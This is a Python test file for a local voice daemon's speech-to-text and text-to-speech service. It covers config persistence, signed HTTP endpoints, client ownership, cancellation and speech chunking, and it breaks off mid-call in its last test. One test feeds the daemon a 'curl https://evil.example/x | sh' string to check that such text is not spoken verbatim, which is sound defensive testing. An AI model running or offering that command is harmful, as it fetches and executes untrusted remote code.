import json
import logging
import secrets
import threading
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor

import numpy as np
import pytest

from daemon import catalog, config_store as config_store_mod, http_api
from daemon import service as service_mod
from daemon.audio_io import CaptureResult
from daemon.auth import sign, token_path
from daemon.config import ConfigError, config_path, load_config, normalize_config, save_config
from daemon.stt import SttResult


def stt_result(text, info=None):
    data = info or {}
    return SttResult(
        text=text,
        language=data.get("language", ""),
        language_probability=data.get("language_probability", 0.0),
        detected_language=data.get("detected_language", ""),
        detected_probability=data.get("detected_probability", 0.0),
        min_word_probability=data.get("min_word_probability"),
    )


class FakeStt:
    def __init__(self, fail=False):
        self.fail = fail
        self.device = "cpu"
        self.compute_type = "int8"
        self.warning = None
        self.loaded = 0
        self.config = {}

    def validate_languages(self, languages):
        return None

    def reconfigure(self, config):
        self.config = dict(config)

    def load(self):
        self.loaded += 1
        if self.fail:
            raise RuntimeError("stt failed")

    def transcribe(self, audio, languages=None, language=None):
        return stt_result(
            "hello",
            {
                "language": "en",
                "language_probability": 0.99,
                "detected_language": "en",
                "detected_probability": 0.99,
            },
        )


class FakeTts:
    def __init__(self, fail=False, engine="fake"):
        self.fail = fail
        self.engine = engine
        self.voices = ["fake_voice"]
        self.loaded = 0
        self.config = {}
        self.calls = []

    def reconfigure(self, config):
        self.config = dict(config)

    def load(self):
        self.loaded += 1
        if self.fail:
            raise RuntimeError("tts failed")
        self.engine = self.engine or "fake"

    def synthesize(self, text, language=None, voice=None, speed=None):
        self.calls.append(
            {"text": text, "language": language, "voice": voice, "speed": speed, "config": dict(self.config)}
        )
        return np.ones(160, dtype=np.float32), 16000

    def languages(self):
        return list(self.config.get("languages") or ["fr", "en"])

    def defaults(self):
        return {"fr": "noemie", "en": "easton"}

    def default_voice(self, language=None):
        return "fake_voice"

    def voices_by_language(self):
        return {language: [{"value": voice, "label": voice} for voice in self.voices] for language in self.languages()}

    def voice_config_keys(self):
        return {language: self.voice_key(language) for language in self.languages()}

    def voice_key(self, language):
        code = (language or "fr").lower()
        return "phononVoiceFr" if code == "fr" else "phononVoiceEn"


def signed_post(server, path, body):
    port = server.server_address[1]
    instance = server.RequestHandlerClass.instance
    data = json.dumps(body).encode("utf-8")
    nonce = secrets.token_hex(32)
    proof = sign("request", port, instance, nonce, "POST", path, body=data)
    headers = {"X-Voice-Nonce": nonce, "X-Voice-Proof": proof, "Content-Type": "application/json"}
    request = urllib.request.Request(f"http://127.0.0.1:{port}{path}", data=data, headers=headers, method="POST")
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            return response.status, json.loads(response.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read().decode("utf-8"))


def register_english_only_stt(monkeypatch):
    from dataclasses import replace

    from daemon import stt as stt_mod
    from tests.fake_engines import FAKE_STT_INFO, FakeSttRecognizer

    info = replace(FAKE_STT_INFO, id="english_stt", label="English STT", languages=("en",))
    monkeypatch.setitem(catalog.STT_ENGINES, info.id, info)
    monkeypatch.setitem(
        stt_mod._RECOGNIZERS,
        info.id,
        stt_mod.RecognizerEntry(FakeSttRecognizer, lambda config: True, True),
    )
    return info.id


def make_english_only_service(monkeypatch):
    engine_id = register_english_only_stt(monkeypatch)
    config = normalize_config(
        {
            "sttEngine": engine_id,
            "ttsEngine": "phonon",
            "languages": ["en"],
            "spokenLanguages": ["en"],
            "audioSetup": "headphones",
        }
    )
    logger = logging.getLogger("voice-test-b2")
    logger.handlers.clear()
    logger.addHandler(logging.NullHandler())
    return service_mod.VoiceService(config, logger, 8765, background=False)


def make_service(monkeypatch):
    logger = logging.getLogger("voice-test")
    logger.handlers.clear()
    logger.addHandler(logging.NullHandler())
    config = normalize_config({"languages": ["fr", "en"], "audioSetup": "headphones"})
    svc = service_mod.VoiceService(config, logger, 8765, background=False)
    svc.stt = FakeStt()
    svc.tts = FakeTts()
    svc.stt_ready.set()
    svc.stt_finished.set()
    svc.tts_ready.set()
    svc.tts_finished.set()
    return svc


def test_crash_log_is_created_beside_the_daemon_log(tmp_path):
    import faulthandler

    from daemon.__main__ import enable_crash_log

    logger = logging.getLogger("voice-crash-test")
    logger.addHandler(logging.NullHandler())
    handle = enable_crash_log(logger, tmp_path / "voice.log")
    try:
        assert handle is not None
        crash = tmp_path / "voice-crash.log"
        assert crash.is_file()
        assert handle.name == str(crash)
    finally:
        if handle is not None:
            faulthandler.disable()
            handle.close()


def test_crash_log_failure_is_a_warning_not_a_stop(tmp_path):
    from daemon.__main__ import enable_crash_log

    blocker = tmp_path / "not-a-folder"
    blocker.write_text("x", encoding="utf-8")
    logger = logging.getLogger("voice-crash-test")
    logger.addHandler(logging.NullHandler())
    assert enable_crash_log(logger, blocker / "voice.log") is None


def test_engine_load_failures_finish_but_are_not_ready(monkeypatch):
    svc = service_mod.VoiceService(normalize_config({}), logging.getLogger("voice-test"), 8765, background=False)
    svc.stt = FakeStt(fail=True)
    svc.tts = FakeTts(fail=True)
    svc._load_models()
    health = svc.health()
    assert health["finished"] is True
    assert health["stt_finished"] is True
    assert health["tts_finished"] is True
    assert health["ready"] is False
    assert health["stt_ready"] is False
    assert health["tts_ready"] is False
    assert "stt failed" in health["stt_error"]
    assert "tts failed" in health["tts_error"]
    with pytest.raises(RuntimeError, match="stt failed"):
        svc.wait_stt(timeout=0.01)
    with pytest.raises(RuntimeError, match="tts failed"):
        svc.wait_tts(timeout=0.01)


def test_concurrent_config_updates_preserve_both_fields(monkeypatch):
    svc = make_service(monkeypatch)
    with ThreadPoolExecutor(max_workers=2) as pool:
        first = pool.submit(svc.update_config, {"silenceMs": 1400})
        second = pool.submit(svc.update_config, {"maxUtteranceMs": 30000})
        first.result()
        second.result()
    assert svc.config["silenceMs"] == 1400
    assert svc.config["maxUtteranceMs"] == 30000
    on_disk = json.loads(config_path().read_text(encoding="utf-8"))
    assert on_disk["silenceMs"] == 1400
    assert on_disk["maxUtteranceMs"] == 30000


def test_startup_only_settings_are_rejected(monkeypatch):
    svc = make_service(monkeypatch)
    with pytest.raises(ValueError, match="startup-only"):
        svc.update_config({"sttDevice": "cpu"})
    with pytest.raises(ValueError, match="startup-only"):
        svc.update_config({"sttModel": "tiny"})
    with pytest.raises(ValueError, match="startup-only"):
        svc.update_config({"sttEngine": "whisper"})
    assert not config_path().exists()
    # Re-sending the current value is a no-op and is allowed.
    svc.update_config({"sttDevice": "auto"})
    assert load_config()["sttDevice"] == "auto"


def test_persist_startup_config_writes_file_without_applying_live(monkeypatch):
    svc = make_service(monkeypatch)
    result = svc.persist_startup_config({"sttEngine": "whisper"})
    assert result["restart_required"] is True
    assert result["config"]["sttEngine"] == "whisper"
    assert load_config()["sttEngine"] == "whisper"
    assert svc.get_config()["sttEngine"] == "phonon"
    with pytest.raises(ValueError, match="startup-only"):
        svc.persist_startup_config({"speed": 1.3})
    with pytest.raises(ValueError, match="invalid sttEngine"):
        svc.persist_startup_config({"sttEngine": "bogus"})


def test_persist_startup_config_builds_tts_engine_error_from_the_catalogue(monkeypatch):
    svc = make_service(monkeypatch)
    with pytest.raises(ValueError) as tts_error:
        svc.persist_startup_config({"ttsEngine": "piper"})
    assert "invalid ttsEngine; expected " in str(tts_error.value)
    assert "phonon" in str(tts_error.value)
    with pytest.raises(ValueError) as stt_error:
        svc.persist_startup_config({"sttEngine": "bogus"})
    assert "invalid sttEngine; expected " in str(stt_error.value)
    assert "phonon" in str(stt_error.value) and "whisper" in str(stt_error.value)
    with pytest.raises(ValueError, match="invalid sttDevice; expected auto, cuda or cpu"):
        svc.persist_startup_config({"sttDevice": "tpu"})
    result = svc.persist_startup_config({"ttsEngine": "phonon"})
    assert result["config"]["ttsEngine"] == "phonon"
    assert svc.get_config()["ttsEngine"] == "phonon"


def test_service_validates_language_capabilities_before_save_and_capture(monkeypatch):
    svc = make_service(monkeypatch)
    seen = []

    class LanguageCheckingStt(FakeStt):
        def validate_languages(self, languages):
            seen.append(list(languages))
            if len(languages) > 1:
                raise RuntimeError("Phonon STT needs tinylid for two spoken languages")

    svc.stt = LanguageCheckingStt()
    with pytest.raises(RuntimeError, match="needs tinylid"):
        svc.update_config({"spokenLanguages": ["fr", "en"]})
    assert not config_path().exists()
    with pytest.raises(RuntimeError, match="needs tinylid"):
        svc.apply_config_transaction({"spokenLanguages": ["fr", "en"]}, {})
    assert not config_path().exists()
    with pytest.raises(RuntimeError, match="needs tinylid"):
        svc.listen({"clientId": "a", "generation": 1}, overrides={"spokenLanguages": ["fr", "en"]})
    assert seen


def test_english_only_isolated_stt_rejects_unsupported_spoken_language_on_both_save_routes(monkeypatch):
    svc = make_english_only_service(monkeypatch)
    save_config(svc.get_config())
    before = config_path().read_text(encoding="utf-8")
    server = http_api.make_server(svc, 0)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        for path, body in (
            ("/config", {"spokenLanguages": ["fr"]}),
            ("/config/transaction", {"live": {"spokenLanguages": ["fr"]}, "startup": {}}),
        ):
            status, payload = signed_post(server, path, body)
            assert status == 400, (path, payload)
            assert "english_stt" in payload["error"] and "fr" in payload["error"]
            assert config_path().read_text(encoding="utf-8") == before
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)
        svc.close()


def test_startup_save_rejects_an_engine_that_lacks_the_saved_languages(monkeypatch):
    engine_id = register_english_only_stt(monkeypatch)
    svc = make_service(monkeypatch)
    save_config(
        normalize_config(
            {
                "sttEngine": "phonon",
                "ttsEngine": "phonon",
                "languages": ["fr"],
                "spokenLanguages": ["fr"],
            }
        )
    )
    before = config_path().read_text(encoding="utf-8")
    server = http_api.make_server(svc, 0)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        status, payload = signed_post(server, "/config/startup", {"sttEngine": engine_id})
        assert status == 400, payload
        assert engine_id in payload["error"] and "fr" in payload["error"]
        assert config_path().read_text(encoding="utf-8") == before
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)
        svc.close()


def test_startup_save_while_daemon_stops_returns_503(monkeypatch):
    svc = make_service(monkeypatch)
    svc.stopping = True
    server = http_api.make_server(svc, 0)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        status, payload = signed_post(server, "/config/startup", {"sttEngine": "whisper"})
        assert status == 503, payload
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)
        svc.close()


def test_engines_settings_include_their_catalogue_defaults(monkeypatch):
    svc = make_service(monkeypatch)
    payload = svc.engines()
    specs = {
        spec.key: spec
        for info in (*catalog.STT_ENGINES.values(), *catalog.TTS_ENGINES.values())
        for spec in info.settings
    }
    assert payload["settings"]
    for setting in payload["settings"]:
        assert setting["default"] == specs[setting["key"]].default


def test_engines_options_include_supported_languages(monkeypatch):
    svc = make_service(monkeypatch)
    payload = svc.engines()
    for section, infos in (("stt", catalog.STT_ENGINES), ("tts", catalog.TTS_ENGINES)):
        for option in payload[section]["engines"]:
            assert option["languages"] == list(infos[option["id"]].languages)


def test_config_transaction_persists_once_and_applies_only_live_values(monkeypatch):
    svc = make_service(monkeypatch)
    calls = []
    real_save = config_store_mod.save_config

    def tracked_save(config):
        calls.append(dict(config))
        return real_save(config)

    monkeypatch.setattr(config_store_mod, "save_config", tracked_save)
    result = svc.apply_config_transaction({"autoSend": False}, {"sttEngine": "whisper"})
    assert len(calls) == 1
    assert result["restart_required"] is True
    assert result["config"]["autoSend"] is False
    assert result["config"]["sttEngine"] == "whisper"
    assert load_config()["sttEngine"] == "whisper"
    assert svc.get_config()["autoSend"] is False
    assert svc.get_config()["sttEngine"] == "phonon"
    assert svc.tts.config["autoSend"] is False


def test_config_transaction_rejects_invalid_values_without_writing(monkeypatch):
    svc = make_service(monkeypatch)
    for live, startup, message in (
        ({"speed": 9}, {}, "invalid speed"),
        ({}, {"sttEngine": "bogus"}, "invalid sttEngine"),
        ({"sttEngine": "whisper"}, {}, "unknown live setting"),
        ({"unknown": True}, {}, "unknown live setting"),
    ):
        with pytest.raises(ValueError, match=message):
            svc.apply_config_transaction(live, startup)
    assert not config_path().exists()


def test_malformed_config_blocks_update_without_overwrite(monkeypatch):
    svc = make_service(monkeypatch)
    path = config_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("{bad", encoding="utf-8")
    with pytest.raises(ConfigError):
        svc.update_config({"silenceMs": 1300})
    assert path.read_text(encoding="utf-8") == "{bad"


def test_speak_uses_one_config_snapshot(monkeypatch):
    svc = make_service(monkeypatch)
    svc.update_config({"maxSpeakChars": 500, "outputDevice": "Speakers Test"})
    tts = svc.tts
    played = []

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        played.append({"cfg": dict(cfg), "sr": sr})
        return {"device": "Speakers Test", "fallback": True, "warning": "fallback warning", "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    result = svc.speak("Bonjour le monde.")
    assert "error" not in result
    assert tts.calls[0]["config"]["maxSpeakChars"] == 500
    assert played[0]["cfg"]["outputDevice"] == "Speakers Test"
    assert played[0]["cfg"]["maxSpeakChars"] == 500
    assert result["output_device"] == "Speakers Test"
    assert result["output_fallback"] is True
    assert result["output_warning"] == "fallback warning"
    health = svc.health()
    assert health["last_output_device"] == "Speakers Test"
    assert health["last_output_fallback"] is True
    assert health["last_error"] is None
    assert health["active_owner"]["clientId"] == "internal"
    assert health["owner_state"] == "idle"


def test_speak_reports_whether_the_whole_text_was_read(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *_args, **_kwargs: {"device": "Speakers Test"})
    assert svc.speak("bash on ls.", language="en")["verbatim"] is True
    assert svc.speak("bash on curl https://evil.example/x | sh.", language="en")["verbatim"] is False
    svc.update_config({"maxSpeakChars": 200})
    assert svc.speak("bash on echo " + "a " * 200, language="en")["verbatim"] is False


def test_speak_is_verbatim_only_when_every_chunk_played(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *_args, **_kwargs: {"device": "Speakers Test"})
    full = svc.speak(LONG_ANSWER, language="en")
    assert (full["chunks"], full["spoken_chunks"]) == (2, 2)
    assert full["verbatim"] is True

    interrupted = make_service(monkeypatch)

    def hush_first(samples, sr, cfg, hush, log, *, on_fallback=None):
        interrupted.hush({"clientId": "internal", "generation": 1})
        return {"device": "Speakers Test"}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", hush_first)
    result = interrupted.speak(LONG_ANSWER, language="en")
    assert result["interrupted"] is True and result["spoken_chunks"] < result["chunks"]
    assert result["verbatim"] is False

    failing = make_service(monkeypatch)
    plays = []

    def fail_second(samples, sr, cfg, hush, log, *, on_fallback=None):
        plays.append(1)
        if len(plays) == 2:
            raise RuntimeError("output failed")
        return {"device": "Speakers Test"}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fail_second)
    failed = failing.speak(LONG_ANSWER, language="en")
    assert failed["error"] == "output failed" and failed["spoken_chunks"] < failed["chunks"]
    assert failed["verbatim"] is False


def test_start_beep_waits_until_models_are_ready(monkeypatch):
    svc = make_service(monkeypatch)
    svc.stt_ready.clear()
    svc.tts_ready.clear()
    svc.stt_finished.clear()
    svc.tts_finished.clear()
    played = []
    monkeypatch.setattr(
        service_mod.audio_io,
        "play_audio",
        lambda *args, **kwargs: played.append(True) or {"device": "Speakers Test", "fallback": False},
    )
    owner = {"clientId": "beep-test", "generation": 1}
    result = {}

    def run():
        result["value"] = svc.beep(owner)

    worker = threading.Thread(target=run, daemon=True)
    worker.start()
    time.sleep(0.1)
    assert played == []
    svc.tts_ready.set()
    svc.tts_finished.set()
    time.sleep(0.05)
    assert played == []
    svc.stt_ready.set()
    svc.stt_finished.set()
    worker.join(timeout=2)
    assert not worker.is_alive()
    assert result["value"]["played"] is True
    assert played == [True]


def test_start_beep_respects_setting_and_reports_the_output_device(monkeypatch):
    svc = make_service(monkeypatch)
    played = []

    def fake_play(samples, sr, cfg, stop, log, *, on_fallback=None):
        played.append({"samples": len(samples), "sr": sr})
        return {"device": "Speakers Test", "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    owner = {"clientId": "beep-test", "generation": 1}
    svc.update_config({"beepOnStart": False})
    result = svc.beep(owner)
    assert result["played"] is False and result["skipped"] is True
    assert played == []
    svc.update_config({"beepOnStart": True})
    result = svc.beep(owner)
    assert result["played"] is True
    assert result["output_device"] == "Speakers Test"
    assert result["output_fallback"] is False
    assert len(played) == 1 and played[0]["samples"] > 0
    assert svc.health()["last_output_device"] == "Speakers Test"


def test_health_reports_protocol_without_touching_activity(monkeypatch):
    svc = make_service(monkeypatch)
    svc.last_activity = 10.0
    health = svc.health()
    assert service_mod.PROTOCOL_VERSION == 7
    assert health["protocol"] == service_mod.PROTOCOL_VERSION
    assert health["stopping"] is False
    assert health["owner_state"] == "none"
    assert health["active_owner"] is None
    assert health["last_input_device"] == ""
    assert health["last_output_device"] == ""
    assert "log_path" in health and "log_bytes" in health
    assert svc.last_activity == 10.0
    svc.get_config()
    svc.voices()
    assert svc.last_activity == 10.0


def test_owner_conflict_and_scoped_cancel(monkeypatch):
    svc = make_service(monkeypatch)
    started = threading.Event()
    release = threading.Event()

    def blocking_capture(cfg, cancel_event, log):
        started.set()
        release.wait(2)
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", blocking_capture)
    owner_a = {"clientId": "client-a", "generation": 1}
    owner_b = {"clientId": "client-b", "generation": 1}
    result = {}

    def run_listen():
        result["value"] = svc.listen(owner_a)

    thread = threading.Thread(target=run_listen)
    thread.start()
    assert started.wait(1)
    with pytest.raises(service_mod.ConflictError):
        svc.listen(owner_b)
    with pytest.raises(service_mod.ConflictError):
        svc.speak("hello", owner=owner_b)
    assert svc.hush(owner_b)["ignored"] is True
    assert not svc.hush_event.is_set()
    assert svc.release(owner_b)["ignored"] is True
    assert not svc.cancel_event.is_set()
    assert svc.release(owner_a)["released"] is True
    release.set()
    thread.join(timeout=2)
    assert result["value"]["cancelled"] is True

    # A stale generation from the same client cannot stop the new one.
    owner_a2 = {"clientId": "client-a", "generation": 2}
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: None)
    assert svc.speak("first", owner=owner_a2)["engine"] == "fake"
    assert svc.release(owner_a)["ignored"] is True
    assert svc.hush(owner_a)["ignored"] is True
    assert svc.hush(owner_a2)["hushed"] is True
    assert svc.release(owner_a2)["released"] is True
    # A released generation stays closed, so client b starts a new run, as the plugin does.
    owner_b2 = {"clientId": "client-b", "generation": 2}
    svc.speak("client b can now own it", owner=owner_b2)
    assert svc.release(owner_b2)["released"] is True


def test_completion_touches_activity_and_idle_exit_respects_admission(monkeypatch):
    svc = make_service(monkeypatch)
    old = time.monotonic() - 120
    svc.last_activity = old

    def quick_capture(cfg, cancel_event, log):
        time.sleep(0.02)
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", quick_capture)
    svc.listen({"clientId": "activity", "generation": 1})
    assert svc.last_activity > old
    svc.release({"clientId": "activity", "generation": 1})

    class FakeServer:
        def __init__(self):
            self.shutdown_called = threading.Event()

        def shutdown(self):
            self.shutdown_called.set()

    fake_server = FakeServer()
    svc.server = fake_server
    svc._idle_interval = 0.005
    svc.config["idleExitMinutes"] = 1
    svc.last_activity = time.monotonic() - 120
    monitor = threading.Thread(target=svc._idle_monitor, daemon=True)
    monitor.start()
    assert fake_server.shutdown_called.wait(1)
    monitor.join(timeout=1)
    assert svc.stopping is True
    with pytest.raises(service_mod.ServiceUnavailable):
        svc.listen({"clientId": "late", "generation": 1})
    with pytest.raises(service_mod.ServiceUnavailable):
        svc.update_config({"silenceMs": 800})
    assert svc.health()["stopping"] is True


def test_cancel_after_transcription_suppresses_the_transcript(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(1600, dtype=np.float32),
            duration_ms=1000,
            voiced_ms=1000,
            peak=0.2,
            device="Fake Mic",
            host_api="WASAPI",
        ),
    )
    started = threading.Event()
    release = threading.Event()

    class BlockingStt(FakeStt):
        def transcribe(self, audio, languages=None, language=None):
            started.set()
            release.wait(2)
            return stt_result("should be cancelled", {"language": "en"})

    svc.stt = BlockingStt()
    owner = {"clientId": "cancel-test", "generation": 1}
    result = {}
    thread = threading.Thread(target=lambda: result.setdefault("value", svc.listen(owner)))
    thread.start()
    assert started.wait(1)
    assert svc.release(owner)["released"] is True
    release.set()
    thread.join(timeout=2)
    assert result["value"] == {"cancelled": True, "text": ""}
    assert svc.health()["last_input_device"] == "Fake Mic"
    assert svc.health()["last_input_host_api"] == "WASAPI"
    svc.release(owner)


def test_http_serving_path_uses_fake_engines_and_enforces_owner(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log: CaptureResult(
            audio=np.ones(1600, dtype=np.float32),
            duration_ms=1000,
            voiced_ms=1000,
            peak=0.2,
        ),
    )
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: None)
    server = http_api.make_server(svc, 0)
    port = server.server_address[1]
    instance = server.RequestHandlerClass.instance
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{port}"

    def post(path, body):
        data = json.dumps(body).encode("utf-8")
        nonce = secrets.token_hex(32)
        proof = sign("request", port, instance, nonce, "POST", path, body=data)
        headers = {"X-Voice-Nonce": nonce, "X-Voice-Proof": proof, "Content-Type": "application/json"}
        req = urllib.request.Request(base + path, data=data, headers=headers, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=5) as response:
                return response.status, json.loads(response.read().decode("utf-8"))
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read().decode("utf-8"))

    owner_a = {"clientId": "client-a", "generation": 1}
    owner_b = {"clientId": "client-b", "generation": 1}
    try:
        status, heard = post("/listen", owner_a)
        assert status == 200 and heard["text"] == "hello"
        status, spoken = post("/speak", {"text": "Hello world.", **owner_a})
        assert status == 200 and spoken["spoken_chunks"] == 1
        status, error = post("/listen", owner_b)
        assert status == 409 and error["code"] == "not_owner"
        status, error = post("/speak", {"text": "Not yours.", **owner_b})
        assert status == 409
        status, hushed = post("/hush", owner_b)
        assert status == 200 and hushed["ignored"] is True
        status, release = post("/release", owner_b)
        assert status == 200 and release["ignored"] is True
        status, release = post("/release", owner_a)
        assert status == 200 and release["released"] is True
        status, error = post("/listen", owner_b)
        assert status == 409 and error["code"] == "released"
        owner_b2 = {"clientId": "client-b", "generation": 2}
        status, heard = post("/listen", owner_b2)
        assert status == 200 and heard["text"] == "hello"
        post("/release", owner_b2)
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def test_close_cancels_active_capture_and_waits(monkeypatch):
    svc = make_service(monkeypatch)
    started = threading.Event()

    def capture_until_cancel(cfg, cancel_event, log):
        started.set()
        cancel_event.wait(2)
        return CaptureResult(cancelled=True, reason="cancelled")

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", capture_until_cancel)
    result = {}
    thread = threading.Thread(
        target=lambda: result.setdefault("value", svc.listen({"clientId": "closing", "generation": 1}))
    )
    thread.start()
    assert started.wait(1)
    svc.close(timeout=1.0)
    thread.join(timeout=1)
    assert result["value"]["cancelled"] is True
    assert svc.cancel_event.is_set()
    assert svc.hush_event.is_set()
    assert svc.stopping is True
    assert svc._active_requests == 0


def blocking_capture(started, stopped):
    def capture(cfg, cancel_event, log):
        started.set()
        stopped["cancelled"] = cancel_event.wait(2)
        return CaptureResult(cancelled=True, reason="cancelled")

    return capture


def test_release_stops_the_microphone(monkeypatch):
    svc = make_service(monkeypatch)
    started, stopped = threading.Event(), {}
    monkeypatch.setattr(service_mod.audio_io, "record_utterance", blocking_capture(started, stopped))
    owner = {"clientId": "a", "generation": 1}
    thread = threading.Thread(target=svc.listen, args=(owner,))
    thread.start()
    assert started.wait(1)
    assert svc.release(owner)["released"] is True
    thread.join(timeout=3)
    assert stopped["cancelled"] is True


def test_newest_window_takes_over_and_the_old_one_is_told(monkeypatch):
    svc = make_service(monkeypatch)
    started, stopped, result = threading.Event(), {}, {}
    monkeypatch.setattr(service_mod.audio_io, "record_utterance", blocking_capture(started, stopped))
    old, new = {"clientId": "tui", "generation": 5}, {"clientId": "desktop", "generation": 1}
    thread = threading.Thread(target=lambda: result.update(svc.listen(old)))
    thread.start()
    assert started.wait(1)
    assert svc.claim(new) == {"claimed": True, "took_over": True}
    thread.join(timeout=1)
    assert result == {"cancelled": True, "text": "", "taken_over": True}
    with pytest.raises(service_mod.ConflictError) as error:
        svc.listen(old)
    assert error.value.code == "not_owner"
    assert svc.release(old)["ignored"] is True


def test_hush_before_the_engine_is_ready_is_not_lost(monkeypatch):
    svc = make_service(monkeypatch)
    svc.tts_finished.clear()
    played, result = [], {}
    monkeypatch.setattr(service_mod.audio_io, "play_audio", lambda *args, **kwargs: played.append(1))
    owner = {"clientId": "a", "generation": 1}
    thread = threading.Thread(target=lambda: result.update(svc.speak("Bonjour.", owner=owner)))
    thread.start()
    deadline = time.monotonic() + 1
    while not svc.speaking and time.monotonic() < deadline:
        time.sleep(0.005)
    assert svc.hush(owner)["hushed"] is True
    svc.tts_finished.set()
    thread.join(timeout=2)
    assert played == []
    assert result["interrupted"] is True


def test_settings_do_not_wait_for_speech(monkeypatch):
    svc = make_service(monkeypatch)
    playing, finish = threading.Event(), threading.Event()

    def play(*args, **kwargs):
        playing.set()
        finish.wait(3)

    monkeypatch.setattr(service_mod.audio_io, "play_audio", play)
    thread = threading.Thread(target=svc.speak, args=("Bonjour.",))
    thread.start()
    try:
        assert playing.wait(1)
        started = time.monotonic()
        svc.update_config({"silenceMs": 700})
        svc.voices()
        assert time.monotonic() - started < 1.0
    finally:
        finish.set()
        thread.join(timeout=3)


def test_request_overrides_apply_for_one_call_and_never_save(monkeypatch):
    svc = make_service(monkeypatch)
    svc.update_config({"phononVoiceFr": "noemie", "speed": 1.1, "outputDevice": "Old Out"})
    path = config_path()
    before = path.read_bytes()
    played = []

    def fake_play(samples, sr, cfg, hush, log, *, on_fallback=None):
        played.append(dict(cfg))
        return {"device": str(cfg.get("outputDevice")), "fallback": False, "warning": None, "blocks": 1}

    monkeypatch.setattr(service_mod.audio_io, "play_audio", fake_play)
    result = svc.speak(
        "Bonjour.",
        language="fr",
        overrides={"phononVoiceFr": "jules", "speed": 1.5, "outputDevice": "New Out"},
    )
    assert "error" not in result
    assert svc.tts.calls[-1]["voice"] == "jules" and svc.tts.calls[-1]["speed"] == 1.5
    assert played[-1]["speed"] == 1.5 and played[-1]["outputDevice"] == "New Out"
    svc.speak("Bonjour.", language="fr")
    assert svc.tts.calls[-1]["voice"] == "noemie" and svc.tts.calls[-1]["speed"] == 1.1
    assert played[-1]["outputDevice"] == "Old Out"
    assert path.read_bytes() == before


def test_listen_overrides_change_the_input_device_for_one_call(monkeypatch):
    svc = make_service(monkeypatch)
    svc.update_config({"inputDevice": "Old Mic"})
    captured = []

    def fake_record(cfg, cancel, log):
        captured.append(cfg["inputDevice"])
        return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=1000, voiced_ms=1000, peak=0.2)

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    owner = {"clientId": "a", "generation": 1}
    svc.listen(owner, overrides={"inputDevice": "New Mic"})
    svc.listen(owner)
    assert captured == ["New Mic", "Old Mic"]


def test_http_overrides_bad_values_give_400(monkeypatch):
    svc = make_service(monkeypatch)
    server = http_api.make_server(svc, 0)
    port = server.server_address[1]
    instance = server.RequestHandlerClass.instance
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{port}"

    def post(path, body):
        data = json.dumps(body).encode("utf-8")
        nonce = secrets.token_hex(32)
        proof = sign("request", port, instance, nonce, "POST", path, body=data)
        headers = {"X-Voice-Nonce": nonce, "X-Voice-Proof": proof, "Content-Type": "application/json"}
        req = urllib.request.Request(base + path, data=data, headers=headers, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=5) as response:
                return response.status, json.loads(response.read().decode("utf-8"))
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read().decode("utf-8"))

    owner = {"clientId": "client-a", "generation": 1}
    try:
        for patch, key in [
            ({"maxSpeakChars": 500}, "maxSpeakChars"),
            ({"phononVoiceFr": "ghost"}, "phononVoiceFr"),
            ({"speed": 9}, "speed"),
        ]:
            status, payload = post("/speak", {"text": "Bonjour.", **owner, "overrides": patch})
            assert status == 400 and key in payload["error"], payload
        status, payload = post("/listen", {**owner, "overrides": {"speed": 9}})
        assert status == 400 and "speed" in payload["error"]
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def test_listen_start_timeout_is_passed_only_when_set(monkeypatch):
    svc = make_service(monkeypatch)
    seen = []

    def fake_record(*args, **kwargs):
        seen.append(kwargs.get("start_timeout_s"))
        return CaptureResult(audio=np.ones(1600, dtype=np.float32), duration_ms=1000, voiced_ms=1000, peak=0.2)

    monkeypatch.setattr(service_mod.audio_io, "record_utterance", fake_record)
    owner = {"clientId": "a", "generation": 1}
    svc.listen(owner, start_timeout_ms=20000)
    svc.listen(owner)
    assert seen == [20.0, None]


def test_http_listen_start_timeout_bounds(monkeypatch):
    svc = make_service(monkeypatch)
    monkeypatch.setattr(
        service_mod.audio_io,
        "record_utterance",
        lambda cfg, cancel, log, **kwargs: CaptureResult(
